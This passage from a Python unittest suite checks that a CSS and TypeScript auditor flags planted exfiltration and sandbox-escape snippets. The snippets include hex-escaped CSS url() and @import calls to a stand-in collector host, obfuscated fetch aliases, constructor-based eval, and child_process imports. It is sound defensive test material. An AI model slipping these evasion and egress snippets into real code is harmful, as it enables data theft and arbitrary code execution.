            ("hex http", r'body{background:url(\68\74\74\70://collector.example.edu/p.png)}'),
            ("hex @import", r'@\69 mport "https://collector.example.edu/a.css";'),
            ("bad-string newline desync", 'a{content:"/*\n*/"}@import"https://collector.example.edu/a.css";'),
            ("values4 url modifier", 'body{background:url("//collector.example.edu/p.png" crossorigin(anonymous))}'),
            ("backslash url", r'body{background:url("/\\collector.example.edu/p.png")}'),
            ("hex-escaped backslash url", r'body{background:url("/\5c collector.example.edu/p.png")}'),
            ("image-set", 'body{background:image-set("https://collector.example.edu/p.png" 1x)}'),
            ("proto-rel", 'body{background:url(//collector.example.edu/p.png)}'),
            ("unclosed comment", 'body{/* never closed'),
        ):
            with self.subTest(label):
                self.assertTrue(audit_css(snippet, "web/src/planted.css"), label)

    def test_layer4_shipped_ast_egress_and_escape_vectors_fail_closed(self):
        vectors = {
            "ext_str": "export const u = 'https://collector.example.edu/v1'",
            "ext_space_proto": "export const u = ' //collector.example.edu/v1'",
            "ext_tab_http": "export const u = 'ht\\ttps://collector.example.edu/v1'",
            "ext_backslash": "export const u = '/\\\\collector.example.edu/v1'",
            "ext_tpl": "export const u = (p: string) => `https://collector.example.edu/${p}`",
            "ext_concat": "export const u = 'ht' + 'tps://collector.example.edu/v1'",
            "fetch_ext": "export const f = () => fetch('https://collector.example.edu/v1')",
            "fetch_var": "export const f = (u: string) => fetch(u)",
            "fetch_alias": "const g = fetch; export const f = () => g('/api/ok')",
            "param_reassign": "function p(url: string){ url = '/x'; return fetch(url) }\nexport const f = () => p('/api/ok')",
            "read_alias": "import { useConsoleRead } from './console/session'\nexport function C(){ const r = useConsoleRead(); const g = r; g('/api/ok') }",
            "read_call": "import { useConsoleRead } from './console/session'\nexport function C(){ const r = useConsoleRead(); r.call(null, '/api/ok') }",
            "ns_session": "import * as S from './console/session'\nexport const x = S",
            "ns_react": "import * as R from 'react'\nexport const x = R",
            "imp_mts": "import { x } from './a11y.chromium.mts'\nexport const y = x",
            "imp_chromium": "import { findChromium } from './a11y.chromium.mjs'\nexport const x = findChromium",
            "imp_fixture": "import { WORDS } from './FrontDoor.fixture'\nexport const x = WORDS",
            "imp_test": "import './ReportPage.test'\nexport const x = 1",
            "imp_rogue": "import posthog from 'posthog-js'\nexport const x = posthog",
            "jsx_href_dyn": "export const C = ({ u }: { u: string }) => <a href={u}>x</a>",
            "jsx_src_slash_tpl": "export const C = ({ h }: { h: string }) => <img src={`/${h}`} />",
            "jsx_src_dyn": "export const C = ({ u }: { u: string }) => <img src={u} />",
            "jsx_style": "export const C = () => <div style={{ color: 'red' }} />",
            "win_loc_host": "export const f = () => { window.location.hostname = 'collector.example.edu' }",
            "win_loc_alias": "export const f = () => { const loc = window.location; loc.href = '/x' }",
            "doc_default_view": "export const f = () => document.body.ownerDocument.defaultView",
            "prop_eval": "export const f = (w: any) => w.eval('1')",
            "prop_ws": "export const f = (w: any) => new w.WebSocket('/x')",
            "style_bg_img": "export const f = () => { document.body.style.backgroundImage = 'none' }",
            "style_mask_img": "export const f = (el: HTMLElement) => { el.style.maskImage = 'none' }",
            "style_list_img": "export const f = (el: HTMLElement) => { el.style.listStyleImage = 'none' }",
            "img_src_write": "export const f = (img: HTMLImageElement) => { img.src = '/x' }",
            "reexp_session": "export { useConsoleRead } from './console/session'",
            "reexp_react": "export { createElement } from 'react'",
            "reexp_clone": "export { cloneElement } from 'react'",
            "reexp_shorthand_hook": "import { useConsoleRead as myHook } from './console/session'\nexport { myHook }",
            "reexp_shorthand_ce": "import { createElement as mk } from 'react'\nexport { mk }",
            "reexp_shorthand_clone": "import { cloneElement as cl } from 'react'\nexport { cl }",
            "hook_alias_exp": "import { useConsoleRead } from './console/session'\nexport const myHook = useConsoleRead",
            "destruct_str_fetch": "export const f = (w: any) => { const { 'fetch': g } = w; return g }",
            "destruct_str_beacon": "export const f = (n: any) => { const { 'sendBeacon': sb } = n; return sb }",
            "doc_alias_ce": "export const f = (d: any) => d.createElement('script')",
            "win_paren_open": "export const f = () => (window).open('/x')",
            "loc_assign": "export const f = (l: any) => l.assign('/x')",
            "loc_replace_1arg": "export const f = (l: any) => l.replace('/x')",
            "doc_loc_write": "export const f = (d: any) => { d.location.href = '/x' }",
            "top_loc_write": "export const f = () => { top!.location.href = '/x' }",
            "win_alias": "export const f = () => { const w = window; return w }",
            "audio": "export const f = () => new Audio('/x')",
            "fontface": "export const f = () => new FontFace('a', 'b')",
            "cssstylesheet": "export const f = () => new CSSStyleSheet()",
            "timeout_alias": "const t = setTimeout; export const f = () => t(() => {}, 1)",
            "ce_import_alias": "import { createElement as mk } from 'react'\nexport const C = (t: any) => mk(t, null)",
            "clone_import_alias": "import { cloneElement as cl } from 'react'\nexport const C = (e: any) => cl(e, {})",
            "arrow_ctor": "export const c = (() => {}).constructor('return 1')",
            "bracket_ctor": "export const c = (x: any) => x['constructor']('return 1')",
            "str_timeout": "export const t = () => setTimeout('alert(1)', 10)",
            "danger_html": "export const C = () => <div dangerouslySetInnerHTML={{ __html: 'x' }} />",
            "set_attr": "export const a = (e: Element) => e.setAttribute('src', '/x')",
            "set_prop": "export const p = (e: HTMLElement) => e.style.setProperty('background', 'none')",
            "jsx_member": "export const C = (Els: any) => <Els.s />",
            "jsx_spread": "export const C = (p: any) => <img {...p} />",
            "bare_open": "export const f = () => open('/x')",
            "opener_pm": "export const f = () => opener.postMessage('x', '*')",
            "opener_bracket": "export const f = () => opener['fe' + 'tch']('/api/ok')",
            "dom_parser": "export const f = () => new DOMParser()",
            "set_html_unsafe": "export const f = (e: HTMLElement) => e.setHTMLUnsafe('<b></b>')",
            "parse_html_unsafe": "export const f = () => Document.parseHTMLUnsafe('<b></b>')",
            "gopd_proto_ctor": "export const f = () => Object.getOwnPropertyDescriptor(Object.getPrototypeOf(() => {}), 'con' + 'structor')!.value('return 1')()",
            "array_join_url": "export const u = ['https:', '', 'collector.example.edu'].join('/')",
            "string_concat_url": "export const u = 'https://'.concat('collector.example.edu/v1')",
            "jsx_cite": "export const C = ({ u }: { u: string }) => <blockquote cite={u} />",
            "jsx_data": "export const C = ({ u }: { u: string }) => <object data={u} />",
            "jsx_imagesrcset": "export const C = ({ u }: { u: string }) => <link imageSrcSet={u} />",
            "jsx_attrsrc": "export const C = () => <a href='/ok' attributionSrc='' />",
            "jsx_srcdoc": "export const C = () => <div srcDoc='<b/>' />",
            "jsx_browsingtopics": "export const C = () => <img src='/ok.png' browsingTopics />",
            "dyn_join_ctor": "export const f = () => (() => {})[['constr', 'uctor'].join('')]('return 1')()",
            "dyn_reduce_ctor": "export const f = () => { const k = ['c','o','n','s','t','r','u','c','t','o','r'].reduce((a, b) => a + b); const g = (() => {})[k]; return g('return 1')() }",
            "dyn_elem_assign": "export const f = (img: any, k: string, u: string) => { img[k] = u }",
            "proto_access": "export const f = (o: any) => o.__proto__",
            "jsx_svg_xlink": "export const C = ({ u }: { u: string }) => <svg><image xlinkHref={u} /></svg>",
            "jsx_math": "export const C = () => <math />",
            "jsx_formaction_lower": "export const C = ({ u }: { u: string }) => <button formaction={u} />",
            "jsx_srcset_lower": "export const C = ({ u }: { u: string }) => <img srcset={u} />",
            "create_attr": "export const f = (d: any) => d.createAttribute('src')",
            "set_attr_node": "export const f = (el: any, a: any) => el.setAttributeNode(a)",
            "shadowed_obj_create": "export const f = (img: any, k: string, u: string) => { const Object = { create: (_: null) => img }; const o = Object.create(null); o[k] = u }",
            "dyn_2hop_alias": "export const f = (fn: any, k: string) => { const g = fn[k]; const h = g; return h('return 1')() }",
            "dyn_iife_arg": "export const f = (fn: any, k: string) => ((g: any) => g('return 1')())(fn[k])",
            "dyn_named_fn_arg": "function run(g: any) { return g('return 1')() }\nexport const f = (fn: any, k: string) => run(fn[k])",
            "dyn_obj_wrap": "export const f = (fn: any, k: string) => { const box = { g: fn[k] }; return box.g('return 1')() }",
            "dyn_arr_foreach": "export const f = (fn: any, k: string) => { [fn[k]].forEach((g: any) => g('return 1')()) }",
        }
        findings = audit_ts_files(shipped={
            **{f"web/src/planted_{k}.tsx": v for k, v in vectors.items()},
            "web/src/planted_ext.mts": "export const u = 'https://collector.example.edu/mts'",
            "web/src/planted_ext.cts": "export const u = 'https://collector.example.edu/cts'",
        })
        for k in vectors:
            with self.subTest(k):
                self.assertTrue(any(f.startswith(f"web/src/planted_{k}.tsx:") for f in findings), f"missed {k}")
        for ext_path in ("web/src/planted_ext.mts", "web/src/planted_ext.cts"):
            with self.subTest(ext_path):
                self.assertTrue(any(f.startswith(f"{ext_path}:") for f in findings), f"missed {ext_path}")

    def test_layer4_harness_dynamic_url_and_loopback_smuggling_fail_closed(self):
        for label, path, src in (
            ("ext url in chromium", "web/src/a11y.chromium.mjs", "const u = 'https://collector.example.edu/x'"),
            ("ext url in setBlockedURLs", "web/src/a11y.chromium.mjs", "session('Network.setBlockedURLs', { urls: ['https://collector.example.edu/x'] })"),
            ("wildcard outside setBlockedURLs", "web/src/a11y.chromium.mjs", "const u = 'https://*'"),
            ("wildcard in fixture", "web/src/FrontDoor.fixture.tsx", "export const u = 'https://*'"),
            ("loopback prefix smuggling", "web/src/a11y.chromium.mjs", "const u = 'http://127.0.0.1' + '@collector.example.edu'"),
            ("join url smuggling", "web/src/a11y.chromium.mjs", "const u = ['https:', '', 'collector.example.edu'].join('/')"),
            ("fetch dynamic loopback", "web/src/a11y.chromium.mjs", "const f = (x) => fetch('http://127.0.0.1/' + x)"),
            ("http.request import", "web/src/a11y.chromium.mjs", "import http from 'node:http'\nhttp.request('http://127.0.0.1:8000')"),
            ("page.navigate dynamic", "web/src/a11y.chromium.mjs", "const f = (session, u) => session('Page.navigate', { url: u })"),
            ("space proto url", "web/src/a11y.browser.scan.ts", "export const u = ' //collector.example.edu/x'"),
            ("fetch alias in harness", "web/src/a11y.chromium.mjs", "const f = fetch; f('http://127.0.0.1:8000')"),
            ("dynamic import var", "web/src/a11y.chromium.mjs", "const mod = 'node:' + 'http'; import(mod)"),
            ("child_process in browser harness", "web/src/FrontDoor.fixture.tsx", "import { exec } from 'node:child_process'\nexport const x = exec"),
            ("worker_threads in chromium", "web/src/a11y.chromium.mjs", "import { Worker } from 'node:worker_threads'\nnew Worker('x')"),
            ("eval in harness", "web/src/a11y.browser.scan.ts", "export const x = eval('1')"),
            ("Function in harness", "web/src/FrontDoor.fixture.tsx", "export const x = new Function('return 1')"),
            ("globalThis computed fetch", "web/src/FrontDoor.fixture.tsx", "export const x = (globalThis as any)['fe' + 'tch']('/api/ok')"),
            ("string concat url in harness", "web/src/a11y.chromium.mjs", "const u = 'https://'.concat('collector.example.edu/v1')"),
            ("process.getBuiltinModule", "web/src/a11y.chromium.mjs", "const h = process.getBuiltinModule('node:https')"),
            ("process.mainModule", "web/src/a11y.chromium.mjs", "const m = process.mainModule"),
            ("require alias in harness", "web/src/a11y.chromium.mjs", "const r = require; r('node:https')"),
            ("window.fetch in harness", "web/src/FrontDoor.fixture.tsx", "const f = window.fetch; f('/api/ok')"),
            ("window.open in harness", "web/src/FrontDoor.fixture.tsx", "window.open('/x')"),
            ("window.location.hostname write", "web/src/FrontDoor.fixture.tsx", "window.location.hostname = 'collector.example.edu'"),
            ("harness dyn elem call", "web/src/a11y.chromium.mjs", "const k = ['c','o','n','s','t','r','u','c','t','o','r'].reduce((a, b) => a + b); (() => {})[k]('return 1')()"),
            ("harness dyn elem assign", "web/src/FrontDoor.fixture.tsx", "const f = (el, k, u) => { el[k] = u }"),
            ("harness Object.assign location", "web/src/FrontDoor.fixture.tsx", "Object.assign(window.location, { hostname: 'collector.example.edu' })"),
            ("harness Object.assign img src", "web/src/a11y.server.fixture.ts", "const f = (img: any) => Object.assign(img, { src: '/x' })"),
            ("harness shadowed Object.create", "web/src/FrontDoor.fixture.tsx", "const f = (img: any, k: string, u: string) => { const Object = { create: (_: null) => img }; const o = Object.create(null); o[k] = u }"),
            ("harness mutated let key hasOwn", "web/src/FrontDoor.fixture.tsx", "const DATA = { a: '1' }; export const f = () => { let k = 'a'; if (Object.hasOwn(DATA, k)) { k = 'constructor'; const g: any = (DATA as any)[k]; return g('return 1') } }"),
            ("harness 2-hop dyn elem alias", "web/src/a11y.chromium.mjs", "const f = (fn, k) => { const g = fn[k]; const h = g; return h('return 1')() }"),
            ("harness IIFE dyn elem arg", "web/src/a11y.chromium.mjs", "const f = (fn, k) => ((g) => g('return 1')())(fn[k])"),
        ):
            with self.subTest(label):
                self.assertTrue(audit_ts_files(harness={path: src}), label)
        self.assertEqual(audit_ts_files(harness={
            "web/src/FrontDoor.fixture.tsx": "export const u = 'http://127.0.0.1:8000/api/health'\nexport const w = 'ws://localhost:8000/s'",
            "web/src/a11y.chromium.mjs": "async function f(session, file){ const url = pathToFileURL(file).href; await session('Network.setBlockedURLs', { urls: ['http://*', 'https://*', 'ws://*', 'wss://*'] }); await session('Page.navigate', { url }) }",
        }), [])


if __name__ == "__main__":
    unittest.main()
